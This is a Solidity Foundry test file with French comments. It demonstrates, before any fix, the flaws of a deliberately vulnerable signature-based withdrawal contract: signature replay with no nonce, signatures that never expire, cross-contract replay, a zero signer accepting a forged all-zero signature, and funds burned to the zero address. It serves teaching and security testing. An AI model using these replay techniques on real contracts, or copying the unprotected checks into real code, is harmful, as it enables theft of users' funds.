// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test} from "forge-std/Test.sol";
import {VulnerableSignatureReplay} from "../src/VulnerableSignatureReplay.sol";

/// AVANT correction : une seule signature suffit pour vider le contrat.
/// Chaque test correspond à une protection absente : nonce, expiration, domaine, signataire nul.
contract VulnerableSignatureReplayTest is Test {
    uint256 private immutable SIGNER_KEY = vm.createWallet("lab-signer").privateKey;
    uint256 private constant AMOUNT = 1 ether;

    VulnerableSignatureReplay public target;
    address public signer = vm.addr(SIGNER_KEY);
    address payable public recipient = payable(makeAddr("recipient"));

    function setUp() public {
        target = new VulnerableSignatureReplay(signer);
        vm.deal(address(target), 10 ether);
    }

    function _signOnce() private view returns (uint8 v, bytes32 r, bytes32 s) {
        return vm.sign(SIGNER_KEY, keccak256(abi.encodePacked(recipient, AMOUNT)));
    }

    /// Pas de nonce : la même signature est acceptée deux fois.
    function testSignatureReplay() public {
        (uint8 v, bytes32 r, bytes32 s) = _signOnce();

        target.withdrawWithSignature(recipient, AMOUNT, v, r, s);
        target.withdrawWithSignature(recipient, AMOUNT, v, r, s);

        assertEq(recipient.balance, 2 ether);
        assertEq(address(target).balance, 8 ether);
    }

    /// Pas d'expiration : la signature reste valable dix ans plus tard.
    function testSignatureNeverExpires() public {
        (uint8 v, bytes32 r, bytes32 s) = _signOnce();

        vm.warp(block.timestamp + 3650 days);
        target.withdrawWithSignature(recipient, AMOUNT, v, r, s);

        assertEq(recipient.balance, 1 ether);
    }

    /// Pas de séparation de domaine : la signature marche aussi sur un autre contrat.
    function testCrossContractReplay() public {
        VulnerableSignatureReplay otherTarget = new VulnerableSignatureReplay(signer);
        vm.deal(address(otherTarget), 10 ether);

        (uint8 v, bytes32 r, bytes32 s) = _signOnce();
        target.withdrawWithSignature(recipient, AMOUNT, v, r, s);
        otherTarget.withdrawWithSignature(recipient, AMOUNT, v, r, s);

        assertEq(recipient.balance, 2 ether);
    }

    /// ecrecover renvoie address(0) sur une signature invalide : si signer vaut 0, tout est accepté.
    function testZeroSignerAcceptsForgedSignature() public {
        VulnerableSignatureReplay misconfigured = new VulnerableSignatureReplay(address(0));
        vm.deal(address(misconfigured), 10 ether);

        misconfigured.withdrawWithSignature(recipient, 10 ether, 0, bytes32(0), bytes32(0));

        assertEq(recipient.balance, 10 ether);
    }

    /// Destinataire non vérifié : l'ETH envoyé à l'adresse nulle est détruit.
    function testZeroRecipientBurnsFunds() public {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_KEY, keccak256(abi.encodePacked(address(0), AMOUNT)));

        target.withdrawWithSignature(payable(address(0)), AMOUNT, v, r, s);

        assertEq(address(0).balance, AMOUNT);
    }
}
